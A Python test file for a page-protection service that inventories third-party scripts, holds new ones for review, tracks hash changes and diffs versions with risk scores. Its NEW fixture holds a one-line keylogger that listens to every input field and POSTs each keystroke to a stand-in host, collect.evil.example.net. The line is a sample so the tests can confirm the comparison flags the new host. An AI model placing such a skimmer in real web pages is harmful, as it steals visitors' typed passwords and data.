"""New scripts wait for a review, and a change can be looked at before it is approved."""

import hashlib
import time

import pytest
from app.models.models import PageProtectAssetContent, PageProtectScript, PageProtectScriptAnalysis
from app.services import page_protect_hasher as hasher
from app.services import page_protect_review as review
from app.services.page_protect import get_stats
from app.services.page_protect_analysis import content_hash
from app.services.page_protect_grouping import consolidate_scripts, upsert_inventory
from app.services.page_protect_hasher import FetchResult
from sqlalchemy import update
from tests.factories import make_page_protect_script

OLD = "function track(){\n  send('page');\n}\ntrack();\n"
NEW = (
    "function track(){\n  send('page');\n}\ntrack();\n"
    "document.querySelectorAll('input').forEach(i=>i.addEventListener('keydown',e=>"
    "fetch('https://collect.evil.example.net/x',{method:'POST',body:e.key})));\n"
)


def _store(db, content_hash, content):
    db.add(PageProtectAssetContent(hash=content_hash, content=content, size=len(content), source="server"))
    db.flush()


@pytest.mark.parametrize(("kind", "status"), [("script", "new"), ("frame", "new"), ("img", None), ("style", None)])
def test_only_what_runs_code_has_to_be_reviewed(db, kind, status):
    row = upsert_inventory(db, f"https://cdn.example.com/{kind}", kind, "cdn.example.com", "beacon")
    assert row.review_status == status


def test_new_scripts_are_counted_until_approved(db):
    row = upsert_inventory(db, "https://cdn.example.com/a.js", "script", "cdn.example.com", "beacon")
    make_page_protect_script(db, url="https://cdn.example.com/old.js")  # from before there were reviews
    assert get_stats(db)["new_scripts"] == 1
    review.approve(db, row, approved_by="ana", note="  Chat widget, ticket 12 ")
    assert (row.review_status, row.reviewed_by, row.notes) == ("approved", "ana", "Chat widget, ticket 12")
    assert row.reviewed_at is not None
    assert get_stats(db)["new_scripts"] == 0


def test_seen_again_stays_approved(db):
    row = upsert_inventory(db, "https://cdn.example.com/a.js", "script", "cdn.example.com", "beacon")
    review.approve(db, row, approved_by="ana")
    again = upsert_inventory(db, "https://cdn.example.com/a.js", "script", "cdn.example.com", "beacon")
    assert again.id == row.id
    assert again.review_status == "approved"


def test_approving_a_change_makes_it_the_known_content(db):
    row = make_page_protect_script(db, last_hash="new", hash_changed=True, notes="keep me")
    row.first_hash = row.previous_hash = "old"
    review.approve(db, row, approved_by="ana", expected_hash="new")
    assert (row.first_hash, row.last_hash, row.hash_changed, row.previous_hash) == ("new", "new", False, None)
    assert row.notes == "keep me"


@pytest.mark.parametrize("seen", [{"expected_hash": "seen"}, {"expected_client_hash": "seen"}])
def test_content_that_changed_again_is_not_approved_unseen(db, seen):
    row = make_page_protect_script(db, last_hash="newer", hash_changed=True)
    with pytest.raises(review.ContentChanged):
        review.approve(db, row, approved_by="ana", **seen)
    assert row.hash_changed is True
    assert row.review_status is None


def _meanwhile(db, row, **values):
    """Somebody else writes the row: ``row`` in memory does not know."""
    db.execute(
        update(PageProtectScript)
        .where(PageProtectScript.id == row.id)
        .values(**values)
        .execution_options(synchronize_session=False)
    )


def test_a_change_is_only_approved_by_its_hash(db):
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    with pytest.raises(review.ContentChanged):
        review.approve(db, row, approved_by="ana")
    assert (row.hash_changed, row.review_status) == (True, None)


def test_a_version_stored_at_the_same_moment_is_not_approved(db):
    row = make_page_protect_script(db, last_hash="seen", hash_changed=True)
    assert row.last_hash == "seen"
    _meanwhile(db, row, last_hash="newer")
    with pytest.raises(review.ContentChanged):
        review.approve(db, row, approved_by="ana", expected_hash="seen")
    db.refresh(row)
    assert (row.last_hash, row.hash_changed, row.review_status) == ("newer", True, None)


def test_many_are_approved_as_they_are_now(db):
    rows = [make_page_protect_script(db, url=f"https://cdn.example.com/{n}.js") for n in range(3)]
    for row in rows:
        row.review_status = "new"
    db.flush()
    _meanwhile(db, rows[1], hash_changed=True)
    _meanwhile(db, rows[2], client_hash_mismatch=True)
    assert review.approve_new(db, {r.id for r in rows}, approved_by="ana") == 1
    db.expire_all()
    assert [r.review_status for r in rows] == ["approved", "new", "new"]


def test_a_change_right_after_an_approval_is_flagged(db, monkeypatch):
    """The approval came while the hash check was fetching, with the old state in memory."""
    row = make_page_protect_script(db, last_hash="seen", hash_changed=True)
    row.first_hash = row.previous_hash = "old"
    db.commit()
    assert row.hash_changed is True

    def fetch(script):
        _meanwhile(db, script, hash_changed=False, first_hash="seen", previous_hash=None, review_status="approved")
        return FetchResult(hash="newer", content="x", size=1, content_type="text/javascript")

    monkeypatch.setattr(hasher, "hash_script", fetch)
    hasher.check_script(db, row)
    db.commit()
    assert (row.last_hash, row.hash_changed, row.previous_hash) == ("newer", True, "seen")
    assert row.review_status == "approved"


def test_a_change_reported_by_browsers_right_after_an_approval_is_flagged(db):
    row = make_page_protect_script(db, last_hash="seen", hash_changed=True)
    row.first_hash = "old"
    db.commit()
    assert row.hash_changed is True
    _meanwhile(db, row, hash_changed=False, first_hash="seen")
    hasher.apply_client_hash(db, row, "newer")  # the server cannot fetch this one
    db.commit()
    assert (row.last_hash, row.hash_changed, row.previous_hash) == ("newer", True, "seen")


def test_content_of_an_address_that_was_replaced_meanwhile_is_not_stored(db, monkeypatch):
    row = make_page_protect_script(db, url="https://cdn.example.com/app.1.js", last_hash="one")
    db.commit()

    def fetch(script):
        _meanwhile(db, script, url="https://cdn.example.com/app.2.js", last_hash=None)
        return FetchResult(hash="of app.1", content="x", size=1, content_type="text/javascript")

    monkeypatch.setattr(hasher, "hash_script", fetch)
    assert hasher.check_script(db, row) is None
    assert (row.url, row.last_hash, row.hash_changed) == ("https://cdn.example.com/app.2.js", None, False)


def test_an_asset_deleted_during_the_check_does_not_stop_the_others(db, monkeypatch):
    rows = [make_page_protect_script(db, url=f"https://cdn.example.com/{n}.js") for n in range(3)]
    ids = [r.id for r in rows]
    db.commit()

    def fetch(script):
        if script.id == ids[0]:  # itself, and one that is still to come
            db.query(PageProtectScript).filter(PageProtectScript.id.in_(ids[:2])).delete(synchronize_session=False)
        return FetchResult(hash="h", content="x", size=1, content_type="text/javascript")

    monkeypatch.setattr(hasher, "hash_script", fetch)
    assert hasher.check_all_scripts(db, force=True) == 1
    assert [(r.id, r.last_hash) for r in db.query(PageProtectScript)] == [(ids[2], "h")]


def test_other_content_in_browsers_has_to_be_approved_by_its_own_hash(db):
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    row.client_hash, row.client_hash_mismatch = "client", True
    review.approve(db, row, approved_by="ana", expected_hash="new")
    assert (row.hash_changed, row.client_hash_mismatch) == (False, True)
    review.approve(db, row, approved_by="ana", expected_hash="new", expected_client_hash="client")
    assert row.client_hash_mismatch is False


def _serve(monkeypatch, text):
    body = text.encode()
    result = FetchResult(hash=hashlib.sha256(body).hexdigest(), content=text, size=len(body), content_type="text/javascript")
    monkeypatch.setattr(hasher, "hash_script", lambda script: result)
    return result.hash


def test_a_change_keeps_the_hash_from_before_it_was_flagged(db, monkeypatch):
    row = make_page_protect_script(db)
    first = _serve(monkeypatch, "1")
    hasher.check_script(db, row)
    for text in ("2", "3"):
        last = _serve(monkeypatch, text)
        hasher.check_script(db, row)
    assert (row.hash_changed, row.previous_hash, row.last_hash) == (True, first, last)


def test_what_changed(db):
    _store(db, "old", OLD)
    _store(db, "new", NEW)
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    row.previous_hash = "old"
    result = review.compare(db, row)
    assert result["kind"] == "changed"
    assert result["before"]["available"] and result["after"]["available"]
    assert result["after"]["risk_score"] > result["before"]["risk_score"]
    assert result["behaviors_added"]
    assert "third_party_endpoints" not in {b["id"] for b in result["behaviors_added"]}
    assert result["behaviors_removed"] == []
    assert result["hosts_added"] == ["collect.evil.example.net"]
    assert result["hosts_removed"] == []
    assert {line["type"] for line in result["lines"]} == {"same", "added"}
    assert any("keydown" in line["text"] for line in result["lines"] if line["type"] == "added")


def test_a_version_has_the_same_score_as_in_the_inventory(db):
    _store(db, "old", OLD)
    _store(db, "new", NEW)
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    row.previous_hash = "old"

    def scores():
        result = review.compare(db, row)
        return result["before"]["risk_score"], result["after"]["risk_score"]

    def analyzed(text, score):
        db.add(
            PageProtectScriptAnalysis(
                script_id=row.id, content_hash=content_hash(text), status="done", risk_score=score, risk_level="low"
            )
        )
        db.flush()

    analyzed(OLD, 33)
    analyzed(NEW, 99)
    assert scores() == (33, 99)


@pytest.mark.parametrize("analyzed", [OLD, NEW])
def test_two_versions_are_rated_the_same_way(db, analyzed):
    _store(db, "old", OLD)
    _store(db, "new", NEW)
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    row.previous_hash = "old"
    code_alone = review.compare(db, row)
    db.add(
        PageProtectScriptAnalysis(
            script_id=row.id, content_hash=content_hash(analyzed), status="done", risk_score=99, risk_level="critical"
        )
    )
    db.flush()
    assert review.compare(db, row) == code_alone


def test_what_browsers_get_is_compared_with_what_the_server_gets(db):
    _store(db, "server", OLD)
    _store(db, "client", NEW)
    row = make_page_protect_script(db, last_hash="server")
    row.client_hash, row.client_hash_mismatch = "client", True
    result = review.compare(db, row)
    assert (result["kind"], result["before"]["hash"], result["after"]["hash"]) == ("mismatch", "server", "client")
    assert result["hosts_added"] == ["collect.evil.example.net"]


def test_a_version_that_was_not_stored_is_named(db):
    _store(db, "new", NEW)
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    row.first_hash = "gone"
    result = review.compare(db, row)
    assert (result["before"]["available"], result["after"]["available"]) == (False, True)
    assert result["after"]["risk_score"] is not None
    assert result["lines"] == []
    assert result["behaviors_added"] == []


def test_minified_code_is_compared_by_statement():
    code = ";".join(f"var a{n}={n}" for n in range(500))
    lines, truncated = review.diff_lines(code, code.replace("a250=250", "a250=eval(x)"))
    assert not truncated
    assert [line for line in lines if line["type"] != "same"] == [
        {"type": "removed", "text": "var a250=250;"},
        {"type": "added", "text": "var a250=eval(x);"},
    ]
    assert len(lines) == 2 + 2 * review.CONTEXT_LINES


@pytest.mark.parametrize("line", ["var x{n}={n};", "}}", "x"])
def test_large_rewrites_are_bounded(line):
    before = "\n".join(line.replace("{n}", str(n)) for n in range(60_000))
    after = "\n".join((line + "/*b*/").replace("{n}", str(n + 7)) for n in range(60_000))
    start = time.monotonic()
    lines, truncated = review.diff_lines(before, after)
    assert time.monotonic() - start < 10
    assert truncated
    assert len(lines) == review.MAX_DIFF_LINES


def test_repetitive_code_just_below_the_limit_is_fast():
    size = int(review.MAX_EXACT_CELLS**0.5)
    before = "\n".join("ab"[n % 2] for n in range(size))
    after = "\n".join("ba"[(n // 3) % 2] for n in range(size))
    start = time.monotonic()
    review.diff_lines(before, after)
    assert time.monotonic() - start < 10


def test_merging_does_not_hide_a_script_that_waits_for_its_review(db):
    known = make_page_protect_script(db, url="https://cdn.example.com/app.js?v=1")
    known.review_status, known.reviewed_by = "approved", "ana"
    new = make_page_protect_script(db, url="https://cdn.example.com/app.js?v=2")
    new.review_status = "new"
    known.url_key = new.url_key = None
    db.commit()
    consolidate_scripts(db, dry_run=False)
    row = db.query(PageProtectScript).one()
    assert (row.review_status, row.reviewed_by) == ("new", None)
